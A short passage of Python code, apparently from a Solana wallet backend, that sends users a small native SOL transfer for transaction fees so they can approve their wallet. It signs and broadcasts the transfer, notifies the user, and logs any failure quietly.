        payload = solana_tx.build_native_transfer(
            collector, wallet["address"], lamports, blockhash)
        tx = solana_tx.Transaction.from_bytes(base64.b64decode(payload))
        tx.sign([keypair])
        await solana_tx.broadcast(rpc, base64.b64encode(bytes(tx)).decode(), last_valid)
        _notify(wallet["user_id"], "transfer", "Gas sent",
                "A little SOL was sent so you can approve the wallet.")
    except Exception as exc:                                    # noqa: BLE001
        logger.debug("gas fairy failed for %s: %s", wallet.get("id"), exc)
